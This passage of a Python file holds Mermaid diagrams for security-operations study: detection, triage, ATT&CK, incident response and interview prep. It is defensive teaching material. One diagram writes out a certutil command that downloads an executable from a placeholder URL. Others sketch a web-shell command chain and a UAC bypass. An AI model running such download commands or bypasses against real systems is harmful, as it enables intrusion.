    S --> E10["10 Process access, e.g. LSASS"]
    S --> E11["11 File create"]
    S --> E13["12/13/14 Registry"]
    S --> E22["22 DNS query"]'''
D['04aab710'] = '''flowchart LR
    P["Program needs admin"] --> U{"UAC prompt"}
    U -->|"Approved"| E["Runs elevated"]
    B["UAC bypass: auto-elevating binary<br/>+ user-writable registry key"] -->|"skips the prompt"| E'''
D['6312acd2'] = '''flowchart LR
    U["Standard user"] -->|"vertical"| A["Admin / root / SYSTEM"]
    U -->|"horizontal"| U2["Another user, same level"]'''

# ---------- Linux ----------
D['b2cdbbce'] = '''flowchart LR
    N["755"] --> O["Owner 7 = 4+2+1<br/>rwx"]
    N --> G["Group 5 = 4+1<br/>r-x"]
    N --> W["Others 5 = 4+1<br/>r-x"]'''
D['04984a86'] = '''flowchart LR
    U["Normal user"] --> B["Runs a SUID-root binary"]
    B --> R["Runs with root privileges"]
    R -->|"if the binary can spawn a shell"| S["Root shell"]'''
D['066805c4'] = '''flowchart TB
    subgraph SU["su"]
        A["Enter root's password"] --> B["Full root shell"]
    end
    subgraph SUDO["sudo"]
        C["Enter your own password"] --> D["One allowed command as root"] --> E["Logged in auth.log / secure"]
    end'''
D['a785d6d1'] = '''sequenceDiagram
    participant C as Client (private key)
    participant S as Server (public key in authorized_keys)
    C->>S: Offers its public key
    S->>C: Key is in authorized_keys, prove you own it
    C->>S: Signature over this session's data, made with the private key
    Note over S: Verifies the signature with the public key
    S->>C: Logged in, the private key never left the client'''

# ---------- SOC ----------
D['b09e2c22'] = '''flowchart LR
    S["Firewalls, endpoints,<br/>servers, cloud, identity"] --> C["Collect"] --> N["Parse and normalize"] --> ST["Store and index"] --> R["Correlation rules"] --> A["Alerts"] --> I["Analyst investigates"]'''
D['50c403c9'] = '''flowchart TB
    TP["True positive<br/>Alert + real attack"]
    FP["False positive<br/>Alert + benign activity"]
    TN["True negative<br/>No alert + nothing bad"]
    FN["False negative<br/>No alert + real attack<br/>most dangerous"]'''
D['1e980030'] = '''flowchart LR
    E["Events<br/>millions"] --> A["Alerts<br/>flagged by rules"] --> I["Incidents<br/>confirmed, need response"]'''
D['abac9476'] = '''flowchart LR
    R["Read the rule"] --> W["Who, what, where, when"] --> V["Validate in raw logs"] --> C["Add context:<br/>asset, user, threat intel"] --> S["Scope: other hosts or users"] --> D{"Decide"}
    D -->|"False positive"| CL["Close with a reason"]
    D -->|"Real or unclear"| ES["Playbook or escalate"]'''
D['adb223fb'] = '''flowchart LR
    subgraph IOC["IOC: it already happened"]
        A["Hash, IP, domain,<br/>file path"]
    end
    subgraph IOA["IOA: behavior in progress"]
        B["Office spawning PowerShell,<br/>LSASS access, mass renames"]
    end
    IOC -.->|"easy to change"| X["Attacker"]
    IOA -.->|"hard to change"| X'''
D['74ccadc4'] = '''flowchart LR
    A["Firewall: SourceAddress"] --> N["Normalized field: src_ip"]
    B["Proxy: client.ip"] --> N
    C["EDR: LocalIP"] --> N
    N --> R["One rule works on every source"]'''
D['16714a38'] = '''flowchart LR
    A["Alert"] --> E["Enrich: threat intel, asset, user"] --> S["Sandbox attachment"] --> D{"Malicious?"}
    D -->|"Yes"| H["Human approves"] --> C["Block IOC, isolate host,<br/>disable account, ticket"]
    D -->|"No"| X["Close"]'''
D['e67e9dbb'] = '''flowchart LR
    N["Noisy rule"] --> A["Find top contributors"] --> T["Narrow, documented exclusion"] --> V["Replay past true positives"] --> M["Track false-positive rate"]'''
D['e2dd96c3'] = '''flowchart LR
    A["09:00 sign-in from Cairo"] -->|"10 minutes"| B["09:10 sign-in from London"]
    B --> Q{"VPN or cloud egress?<br/>Same device? MFA?"}
    Q -->|"Explained"| OK["Close"]
    Q -->|"Not explained"| R["Revoke sessions, reset password,<br/>check MFA methods"]'''
D['8bd10a82'] = '''flowchart LR
    S["Statistics: Conversations,<br/>Protocol Hierarchy"] --> F["Filters: ip.addr, dns, http.request,<br/>tcp.flags.syn==1 && tcp.flags.ack==0"] --> FS["Follow TCP / HTTP stream"] --> EX["Export Objects, hash files"]'''
D['bfcae2a4'] = '''flowchart TB
    S["Strategic<br/>leadership: trends, risk"] --> O["Operational<br/>campaigns, actors, timing"] --> T["Tactical<br/>TTPs for detections"] --> TE["Technical<br/>IPs, domains, hashes"]'''
D['bed40f84'] = '''flowchart LR
    R["TLP:RED<br/>named recipients only"] --> A["TLP:AMBER+STRICT<br/>recipient's organization only"] --> A2["TLP:AMBER<br/>organization and its clients,<br/>need to know"] --> G["TLP:GREEN<br/>community, not public"] --> C["TLP:CLEAR<br/>no limit"]'''
D['f76dbc46'] = '''flowchart TD
    A["Alert queue"] --> B{"Critical asset or privileged account?"}
    B -->|"Yes"| P1["Handle first"]
    B -->|"No"| C{"High-fidelity detection<br/>or active spread?"}
    C -->|"Yes"| P1
    C -->|"No"| P2["Normal order, group related alerts"]'''
D['bdb7ccad'] = '''flowchart LR
    N["NTP time source"] --> A["Firewall"]
    N --> B["Domain controller"]
    N --> C["Endpoints"]
    A --> S["SIEM stores UTC"]
    B --> S
    C --> S
    S --> T["One accurate timeline"]'''
D['74e73350'] = '''flowchart LR
    WS1["Workstation A"] -->|"SMB 445 / RDP 3389 / WinRM 5985"| WS2["Workstation B"]
    WS1 -->|"admin account"| SRV["Server"]
    L["Host logs 4624 type 3 and 10, 4648, 4672,<br/>System 7045, DC 4768/4769/4776,<br/>EDR, east-west flow logs"] -.-> WS2'''

# ---------- Frameworks ----------
D['80bf111e'] = '''flowchart LR
    T["Tactic: Persistence<br/>the why"] --> TE["Technique: T1053.005 Scheduled Task<br/>the how"] --> P["Procedure: schtasks /create runs<br/>a PowerShell loader hourly as SYSTEM"]'''
D['3d34d81d'] = '''flowchart TB
    subgraph R1[" "]
        direction LR
        A["1 Reconnaissance"] --> B["2 Resource Development"] --> C["3 Initial Access"] --> D["4 Execution"] --> E["5 Persistence"]
    end
    subgraph R2[" "]
        direction LR
        F["6 Privilege Escalation"] --> G["7 Stealth"] --> G2["8 Defense Impairment"] --> H["9 Credential Access"] --> I["10 Discovery"]
    end
    subgraph R3[" "]
        direction LR
        J["11 Lateral Movement"] --> K["12 Collection"] --> L["13 Command and Control"] --> M["14 Exfiltration"] --> N["15 Impact"]
    end
    R1 --> R2 --> R3'''
D['bdb7e480'] = '''flowchart LR
    A["Reconnaissance"] --> B["Weaponization"] --> C["Delivery"] --> D["Exploitation"] --> E["Installation"] --> F["Command and Control"] --> G["Actions on Objectives"]'''
D['8a2f0471'] = '''flowchart TB
    T["TTPs: tough"] --- TO["Tools: challenging"] --- A["Network/host artifacts: annoying"] --- DN["Domain names: simple"] --- IP["IP addresses: easy"] --- H["Hash values: trivial"]'''
D['03face09'] = '''flowchart LR
    G["Govern"] --> I["Identify"] --> P["Protect"] --> D["Detect"] --> R["Respond"] --> RC["Recover"]'''
D['603be88f'] = '''flowchart LR
    IN["In<br/>initial foothold"] --> TH["Through<br/>discovery, privilege escalation,<br/>lateral movement"] --> OUT["Out<br/>collection, exfiltration, impact"]'''
D['45ae71da'] = '''flowchart TB
    AD["Adversary"] --- CA["Capability<br/>malware, exploits"]
    AD --- IN["Infrastructure<br/>IPs, domains, C2"]
    CA --- VI["Victim"]
    IN --- VI'''
D['beb88e0c'] = '''flowchart LR
    A["Phishing attachment<br/>T1566.001"] --> B["User execution + PowerShell<br/>T1204, T1059.001"] --> C["Scheduled task<br/>T1053.005"] --> D["LSASS dump<br/>T1003.001"] --> E["SMB admin shares<br/>T1021.002"] --> F["Exfil over C2<br/>T1041"] --> G["Encrypt + delete shadows<br/>T1486, T1490"]'''

# ---------- Vulnerability management ----------
D['23539e5c'] = '''flowchart LR
    subgraph SC["Vulnerability scan"]
        A["Automated, broad, frequent"] --> B["This might be vulnerable"]
    end
    subgraph PT["Penetration test"]
        C["Skilled people, authorized, time-boxed"] --> D["Exploited, here is the proof and impact"]
    end'''
D['ab0f5ed1'] = '''flowchart LR
    CWE["CWE<br/>a weakness type<br/>e.g. CWE-89 SQL injection"] -.->|"a specific flaw of a type"| CVE["CVE<br/>one specific vulnerability<br/>e.g. CVE-2021-44228 Log4Shell"]
    CVE -.->|"scored by"| CVSS["CVSS<br/>severity 0.0 to 10.0<br/>Log4Shell = 10.0"]'''
D['9392d4d2'] = '''flowchart TD
    V["Vulnerability"] --> K{"In CISA KEV or<br/>exploited in the wild?"}
    K -->|"Yes"| U["Urgent"]
    K -->|"No"| E{"Internet-facing or<br/>critical asset?"}
    E -->|"Yes"| H["High priority"]
    E -->|"No"| N["Schedule by CVSS + EPSS"]'''
D['ae2a80bb'] = '''flowchart LR
    R["Red team<br/>emulates attackers"] <-->|"Purple: share and fix together"| B["Blue team<br/>detects and responds"]'''
D['dfceb534'] = '''flowchart LR
    F["Suspicious file"] --> S["Isolated sandbox VM"] --> R["Report: processes, files,<br/>registry, network, domains"] --> I["IOCs + severity"]
    E["Some malware detects VMs<br/>or waits"] -.-> S'''
D['dda53d12'] = '''flowchart TB
    subgraph IAAS["IaaS"]
        I1["Customer: data, identities, apps, OS, network rules"]
        I2["Provider: hypervisor, hardware, data center"]
    end
    subgraph SAAS["SaaS"]
        S1["Customer: data, user access, configuration"]
        S2["Provider: application, platform, infrastructure"]
    end'''

# ---------- Incident response ----------
D['c6555426'] = '''flowchart LR
    P["Preparation"] --> D["Detection and Analysis"] --> C["Containment, Eradication, Recovery"] --> L["Post-Incident Activity"]
    L -.->|"lessons feed back"| P
    C -.->|"new findings"| D'''
D['eeb47fc1'] = '''flowchart TD
    A["User clicked a phishing link"] --> B["Analyze the URL in a sandbox"]
    B --> C{"What happened?"}
    C -->|"Credentials entered"| D["Reset password, revoke sessions,<br/>check sign-ins and mailbox rules"]
    C -->|"File ran"| E["Isolate host with EDR,<br/>investigate the process tree"]
    C -->|"Nothing"| F["Document"]
    D --> G["Scope other recipients, block URL and sender,<br/>purge the email"]
    E --> G'''
D['2ff9b243'] = '''flowchart LR
    A["Ransomware alert"] --> B["Isolate the host via EDR,<br/>don't power off"] --> C["Escalate as critical"] --> D["Scope: account, process,<br/>shares, other hosts, exfil"] --> E["Disable accounts, block IOCs,<br/>protect backups"] --> F["Eradicate, then restore<br/>from clean backups"]'''
D['0759c8fd'] = '''flowchart LR
    A["Break in"] --> B["Steal data"] --> C["Encrypt systems"] --> D["Demand 1: pay for the key"]
    C --> E["Demand 2: pay or data is leaked"]'''
D['a4265d3c'] = '''flowchart LR
    D["Data"] --> C1["Copy 1: production"]
    D --> C2["Copy 2: different media"]
    D --> C3["Copy 3: offsite"]
    C3 --> O["Plus 1 offline or immutable,<br/>0 restore errors"]'''
D['29a23ccc'] = '''flowchart LR
    R["At rest<br/>file shares, databases, cloud"] --- M["In motion<br/>email, web uploads, network"] --- U["In use<br/>USB, print, clipboard on endpoints"]'''
D['915e59ed'] = '''flowchart LR
    A["Archive created: 7z of a Finance folder"] --> B["Large upload to personal cloud<br/>at 2 a.m."] --> C["Volume far above the host baseline"] --> AL["Alert: likely exfiltration"]'''
D['10bd908d'] = '''flowchart LR
    A["Registers, cache"] --> B["Memory: processes,<br/>connections"] --> C["Temporary files"] --> D["Disk"] --> E["Remote logs"] --> F["Archival media"]'''
D['6a1e806c'] = '''flowchart LR
    A["File deleted"] --> B["Index entry removed,<br/>space marked free"] --> C["Data still on disk<br/>until overwritten"] --> D["Forensic carving recovers it"]'''
D['c2ea7efa'] = '''flowchart LR
    A["Attachment"] --> B["Hash + reputation"] --> C["True type by magic bytes"] --> D["Static: strings, macros (olevba), URLs"] --> E["Detonate in a sandbox"] --> F["IOCs: block, search who opened it"]'''
D['8fdac1a1'] = '''flowchart LR
    A["certutil.exe -urlcache -f http://.../a.exe"] --> B["Signed Windows tool,<br/>downloads the payload"]
    C["Detection: unusual arguments,<br/>parent, user, network use"] -.-> B'''
D['b3f6648b'] = '''flowchart LR
    A["Attacker activity"] --> B["Event 1102: Security log cleared"]
    A -->|"already forwarded in real time"| S["SIEM keeps the events"]
    B --> AL["High-priority alert"]'''
D['4e15fc45'] = '''flowchart LR
    C["Containment<br/>stop the spread"] --> E["Eradication<br/>remove the cause and foothold"] --> R["Recovery<br/>restore from clean sources, monitor"]'''
D['7450a1b3'] = '''flowchart LR
    A["POST /uploads/img.aspx<br/>from one IP"] --> W["w3wp.exe"] --> C["cmd.exe"] --> X["whoami, net user, powershell"]'''
D['dab84b35'] = '''flowchart TD
    A["Successful login from an unexpected country"] --> B["Check IP, ASN, device, MFA"]
    B --> C{"Traveling or corporate VPN?"}
    C -->|"Yes, confirmed with the user"| OK["Close"]
    C -->|"No"| D["Revoke sessions, reset password,<br/>review MFA methods, block IP,<br/>check other accounts"]'''
D['6dce888f'] = '''flowchart LR
    H["Hypothesis from intel or ATT&CK"] --> S["Search the data"] --> F{"Found something?"}
    F -->|"Yes"| I["Incident response"]
    F -->|"No"| G["Gap confirmed covered"]
    I --> R["New detection rule"]
    G --> R'''
D['98552599'] = '''flowchart LR
    LB["Last backup<br/>08:00"] -->|"RPO: data you can lose"| O["Outage<br/>12:00"] -->|"RTO: time to restore"| RS["Service back<br/>16:00"]'''

# ---------- Behavioral ----------
D['27fde5f9'] = '''flowchart LR
    A["Present<br/>who you are now"] --> B["Relevant experience<br/>labs, tools, projects"] --> C["Why this role<br/>and what you bring"]'''
D['d352f412'] = '''flowchart LR
    S["Situation"] --> T["Task"] --> A["Action"] --> R["Result + what you changed"]'''
